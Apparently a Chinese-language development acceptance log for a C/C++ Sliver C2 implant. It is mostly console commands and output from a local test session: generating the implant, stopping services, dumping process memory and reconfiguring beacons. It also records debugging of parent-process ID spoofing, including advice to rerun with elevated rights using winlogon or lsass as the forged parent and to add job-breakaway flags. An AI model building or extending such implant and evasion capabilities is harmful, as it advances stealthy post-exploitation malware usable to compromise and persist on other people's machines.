# P2 wave 1 验收（服务端控制台实录）

本文是 **P2 命令对齐 wave 1** 的验收记录，形式是 sliver 服务端控制台的真实操作序列与输出
（不是 PowerShell 脚本）。复现前提：`sliver-server.exe` 已构建、`generate-cpp` 可用
（cmake + MSVC 在 PATH）、**未提权**的普通用户会话。

## 1. 准备

```
sliver > mtls --lport 34999
[*] Successfully started job #1

sliver > generate-cpp --mtls 127.0.0.1:34999 --os windows --arch amd64 --format exe --debug --name p2-accept
[*] Generating new windows/amd64 C/C++ implant (EXECUTABLE)
[*] Build completed in 57s
[*] Implant saved to ...\p2-accept.exe
```

运行产物后：

```
sliver > sessions
 ID          Name         Transport   Remote Address    Hostname          Username   ...
 57c7ef0b    p2-accept    mtls        127.0.0.1:xxxxx   DESKTOP-V3AV2PG   dell       ...

sliver > use 57c7ef0b
[*] Active session p2-accept (57c7ef0b-...)
```

## 2. `env set` / `env unset`（SetEnv 68 / SetEnv 69，UnsetEnv 85）

```
sliver > env set SLIVER_P2_TEST hello-from-p2
[*] Set SLIVER_P2_TEST to hello-from-p2

sliver > env
ALLUSERSPROFILE=C:\ProgramData
...
SLIVER_P2_TEST=hello-from-p2          <-- 变量已进进程环境
windir=C:\WINDOWS

sliver > env unset SLIVER_P2_TEST
[*] Successfully unset SLIVER_P2_TEST

sliver > env
ALLUSERSPROFILE=C:\ProgramData
...
windir=C:\WINDOWS                      <-- SLIVER_P2_TEST 已消失
```

> 注意：`setenv` 只影响**植入体进程自身的环境**（子进程会继承），
> 不会修改系统/用户环境变量。

## 3. `services stop <name>`（StopServiceReq 62）

```
sliver > services stop no-such-service
[!] rpc error: code = FailedPrecondition desc = service-stop: cannot stop the service

sliver > services stop wuauserv
[!] rpc error: code = FailedPrecondition desc = service-stop: cannot stop the service
```

- 第一条：服务不存在 → 预期失败。
- 第二条：`wuauserv` 存在，但**当前会话未提权**，`OpenService(SERVICE_STOP)` 被拒 →
  同样落到这条错误。提权会话（`getsystem` 之后）应返回成功。
- 两条都证明：请求被解码、`SCM` 被调用、结果回到控制台。

> `services start <name>`（StartServiceByName 132）早前已实现，可用同样方式验收。
> `services remove`（RemoveServiceReq 63）在协议层已实现，但客户端没有对应子命令，
> 只能通过离线 harness 驱动。

## 4. 本轮新增的命令清单

| 命令 | 消息 id | 实现位置 | 控制台可验收 |
|---|---|---|---|
| `env set` | SetEnvReq 68 → SetEnv 69 | `dispatch.c:handle_setenv` + `sliver_env_set` | ✅ 本文 §2 |
| `env unset` | UnsetEnvReq 85 → 85 | `dispatch.c:handle_unsetenv` + `sliver_env_unset` | ✅ 本文 §2 |
| `services stop` | StopServiceReq 62 → 62 | `dispatch.c:handle_service_stop` + `sliver_service_stop` | ✅ 本文 §3 |
| `services remove` | RemoveServiceReq 63 → 63 | `dispatch.c:handle_service_remove` + `sliver_service_remove` | ⚠️ 无控制台子命令 |

## 5. 未纳入本轮（与原因）

| 命令 | 原因 |
|---|---|
| `procdump` | 需要 dbghelp 的 MiniDumpWriteDump + 大块内联数据；单独立项 |
| `chown` | Go 参考实现只在 unix 侧注册；Windows 无该 handler |
| `kill-session` | 需要干净的 teardown（子进程/隧道/线程），与 beacon 侧一起设计 |
| `reconfigure` | 需要运行期可变配置结构（beacon interval / C2 列表） |
| `memfiles add/list/rm` | **Windows 参考实现没有该 handler**：Go 植入体用 `memfd_create`（Linux）实现，`list` 列的是 `/proc/<pid>/fd`；Windows 上客户端命令存在但无参考语义，实现等于自创 |
| `execute -o`（PPID） | 走 ExecuteWindowsReq 独立消息，需 PPID 伪造链路 |

## 6. 回归

- `ctest`：8/8
- `inject-config-selftest`（mtls 13 类 RPC + shell）：通过
- `http-stub-selftest`：通过

## 7. `reconfig`（ReconfigureReq 83，**仅 beacon**）

```
sliver > beacons
 ID          Name        Transport   Remote Address   Hostname          ...
 7a42262c    p2c-110102  mtls        127.0.0.1:xxxxx  DESKTOP-V3AV2PG  ...

sliver > use 7a42262c
[*] Active beacon p2c-110102 (7a42262c-...)

sliver > reconfig --beacon-interval 10s --beacon-jitter 2s
[*] Tasked beacon p2c-110102 (7a42262c)
```

植入体日志（`imp.err`）：

```
[info ] runtime: beacon interval -> 10000000000 ns
[info ] runtime: beacon jitter -> 2000000000 ns
```

- 生效范围：`reconnect_interval` / `beacon_interval` / `beacon_jitter` / `c2-uri`；
  `0` / 空串表示"这一项不动"。
- 夹紧：reconnect ≥ 1s，beacon ≥ 5s（服务端生成时的下限一致），jitter ≥ 0。
- `reconfig` 客户端只对 beacon 开放（对 session 会直接拒绝：`Command reconfig is only available for: beacon`）。

## 8. `procdump`（ProcessDumpReq 24 → ProcessDump 25，含 dump 下载链路）

```
sliver > procdump -p 14916 -s D:/GOPATH/src/C2/sliver/build/p2b/implant.mdmp
[*] Process dump stored in: D:/GOPATH/src/C2/sliver/build/p2b/implant.mdmp
```

落盘校验：

```
dump exists: True
dump bytes: 45889
magic: MDMP
```

- 用 `MiniDumpNormal | MiniDumpWithHandleData | MiniDumpWithThreadInfo`。
  **不要**用 `MiniDumpWithFullMemory`：浏览器类进程一次 35 MB+，超过单帧 8 MiB 上限，
  会把会话撑死（本轮实测过一次：`Lost session ... implant connection closed`）。
- dump 走 RPC 内联回传（`ProcessDump{Data=1}`），客户端直接写盘 —— 这就是下载链路。
- `-s` 只接受**正斜杠**路径；反斜杠会被控制台吃掉（实测 `D:GOPATHsrcC2...`）。

## 9. `kill`（KillSessionReq 4）

- 实现：`handle_kill_session` 起一个 1 s 后 `ExitProcess(0)` 的线程，**不回包**
  （与 Go 参考实现一致：server 端 `Kill` RPC 立刻返回 `commonpb.Empty`）。
- ⚠️ **未能在管道式验收里确认**：`kill` 走 `forms.Confirm` 的 TUI 确认框，
  非交互 stdin 答不了（`y` 不会被当成确认）。要验证需要在真实终端里手工按一次回车，
  或给 mtls harness 加一条 KillSessionReq 断言。

## 10. `kill` — harness 收口（离线断言）

控制台的 `kill` 有 TUI 确认框，管道式验收答不了，所以把断言放进 mtls harness：
`tests/mtls-testserver` 在**第 2 条连接**的脚本末尾发 `KillSessionReq`，然后等
yamux `CloseChan()`（植入体退出 → 连接断）。只从第 2 轮开始，保证第一轮的
13 类 RPC + 400+ 帧 shell 已经跑完。

```
[info ] kill-session: exiting                       <- 植入体
KILL ok: the implant exited after KillSessionReq     <- 对端
==> injected-config selftest passed (no arguments, config baked in)
```

`inject-config-selftest.ps1`（非 beacon）现在断言 `KILL ok`，缺失即失败。

## 11. `memfiles` — 明确不提供（不再静默）

已注册三条表项，统一回一个带错误的 `Response`：

| 请求 | id | 回包类型 | 控制台表现 |
|---|---|---|---|
| MemfilesListReq | 115 | Ls (6) | `memfiles are not supported on this build (...)` |
| MemfilesAddReq | 116 | MemfilesAdd (117) | 同上 |
| MemfilesRmReq | 118 | MemfilesRm (119) | 同上 |

理由：参考实现的 memfiles 建立在 Linux `memfd_create` + `/proc/<pid>/fd` 上，
Windows 侧参考实现**没有注册任何 memfiles handler**；在 Windows 上自创语义会让
operator 的后续用法（从 memfile 执行等）失去意义。回包路径与 `services stop`
完全一致（`sliver_empty_response_encode`），后者已在 §3 实测。

## 12. `execute -o`（PPID 伪造，ExecuteWindowsReq 70）

实现：`handle_execute_windows` 解析 `{Path=1, Args=2, Output=3, PPid=10}` → 走
`sliver_proc_exec(..., ppid, ...)`；PPID 由 `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`
落到子进程（该原语此前已用于异步 execute，本轮只是接线）。

控制台序列（控制台语法要点，实测踩到两条）：

```
sliver > execute -o 10892 -- C:\Windows\System32\PING.EXE -n 40 127.0.0.1
[*] Execute: 10892 [C:\Windows\System32\PING.EXE -n 40 127.0.0.1]
```

- **必须加 `--`**：否则 `-NoProfile`/`-Id` 这类参数会被 cobra 当成 `-o/--ppid` 的值
  （实测报 `invalid argument "rofile" for "-P, --ppid"`）。
- **exe 路径用反斜杠**：`C:/Windows/System32/PING.EXE` 会让 CreateProcess 失败
  （chown 允许正斜杠，exec 不允许）。
- 宿主侧判据：`Get-CimInstance Win32_Process -Filter "Name='PING.EXE'"` 看 `ParentProcessId`
  是否等于 `-o` 填的 pid。

⚠️ **未取得正向证据**：本轮三次实测中，植入体侧只出现 `exec: child done status=1`
（旧异步 execute 通道的日志），没有出现新 handler 的 `execute-windows:` 日志 ——
说明该客户端版本对 `-o` 走的仍是 `ExecuteReq`(44) 的异步通道而非
`ExecuteWindowsReq`(70)。下一步排查点：在 dispatch 里记录命中的消息 id。

## 13. `chown`（ChownReq 111 → Chown 112）

实现：Windows 用 `LookupAccountNameA` 把 `uid`/`gid` 解析成 SID，
再 `SetNamedSecurityInfoA(OWNER|GROUP_SECURITY_INFORMATION)`；POSIX 侧用
`getpwnam`/`getgrnam`（数字 id 直接透传）。`Recursive` 暂不支持（显式回错误）。

```
sliver > chown D:/GOPATH/src/C2/sliver/build/p2g/chown-target.txt dell Users
[!] rpc error: code = FailedPrecondition desc = chown: cannot change the owner/group (win32/errno 5)
```

- `errno 5` = **拒绝访问**，符合预期：非提权会话改文件属主/属组需要
  `SeRestorePrivilege`/`SeTakeOwnershipPrivilege`。提权会话（`getsystem`）下应成功。
- 账号解析失败会回 `errno 1332`（name→SID 无映射），不再笼统报错。
- 客户端要求**三个参数**：`chown <path> <uid> <gid>`（只给两个会被 cobra 拒绝）。

### 12.1 排查结果（消息 id 定位）

在 `sliver_rpc_dispatch` 的查表处加了 `rpc: type %u -> handler table row %u`，一轮就把问题按住了：

```
sliver > execute -o 18200 -- PING.EXE -n 40 127.0.0.1        # 错误语法
[debug] rpc: type 44 -> handler table row 10                 # ExecuteReq（老通道）
[warn ] exec: start failed (win32 2, ppid 0)                 # 2 = FILE_NOT_FOUND，ppid 被丢

sliver > execute --ppid 18200 -- PING.EXE -n 40 127.0.0.1    # 正确语法
[debug] rpc: type 70 -> handler table row 34                 # ExecuteWindowsReq（新 handler）
[debug] execute-windows: PING.EXE (args 3, ppid 18200, capture 0)
```

**结论一：flag 是 `--ppid`，没有 `-o` 简写**。`-o` 是 `--output`（捕获），所以
`execute -o 18200 ...` 会把 `18200` 当成**可执行路径**（正是 `win32 2`）。
`--` 仍需要（否则 `-n 40` 之类会被 cobra 当成本命令的 flag）。

**结论二：`ExecuteWindowsReq` 分支本身是通的** —— 命中 row 34、ppid 正确解码并传入
`sliver_proc_exec`。

### 12.2 PPID 证据（部分）

| 试验 | 结果 |
|---|---|
| `--ppid explorer.exe 的 pid` | 子进程照常起来，但父进程是植入体 → `OpenProcess(PROCESS_CREATE_PROCESS)` 被拒，best-effort 回退（无报错） |
| `--ppid 宿主启动的 notepad pid` | 同上，仍回退 |
| `--ppid 植入体自己 `--background` 生的 ping pid` | 属性**确实生效**：子进程立刻 `Exited with status 3221225794`（0xC0000142 STATUS_DLL_INIT_FAILED） |

所以：属性被套用时子进程行为立刻改变（0xC0000142 是伪造父上下文被套用的典型症状），
但**没有拿到"子进程父 pid == 伪造 pid 且子进程存活"的干净证据**。两个卡点：

1. 非提权会话对多数目标 `OpenProcess(PROCESS_CREATE_PROCESS)` 被拒 → 静默回退；
2. 能打开目标时子进程 0xC0000142 起不来（父进程的 session/desktop 上下文问题，
   典型修法是配合 `CREATE_BREAKAWAY_FROM_JOB` 或选同 desktop 的父进程）。

**下一步**（不是玄学，两条都可验证）：提权会话复跑（`getsystem` 后用 winlogon/lsass 作父），
或在 `spawn` 时补 `CREATE_BREAKAWAY_FROM_JOB` 并把 stdout/stderr 用 NUL 兜底。

### 12.3 顺带修的两处

- `resolve_exe` 现在会把正斜杠归一化成反斜杠：`C:/Windows/System32/x.exe` 不再
  `ERROR_FILE_NOT_FOUND`；控制台吃掉反斜杠时也能用 `/` 兜底。
- 异步 execute 启动失败会打印 Win32 码（`exec: start failed (win32 N, ppid M)`），
  否则只有一句 `status=1`。
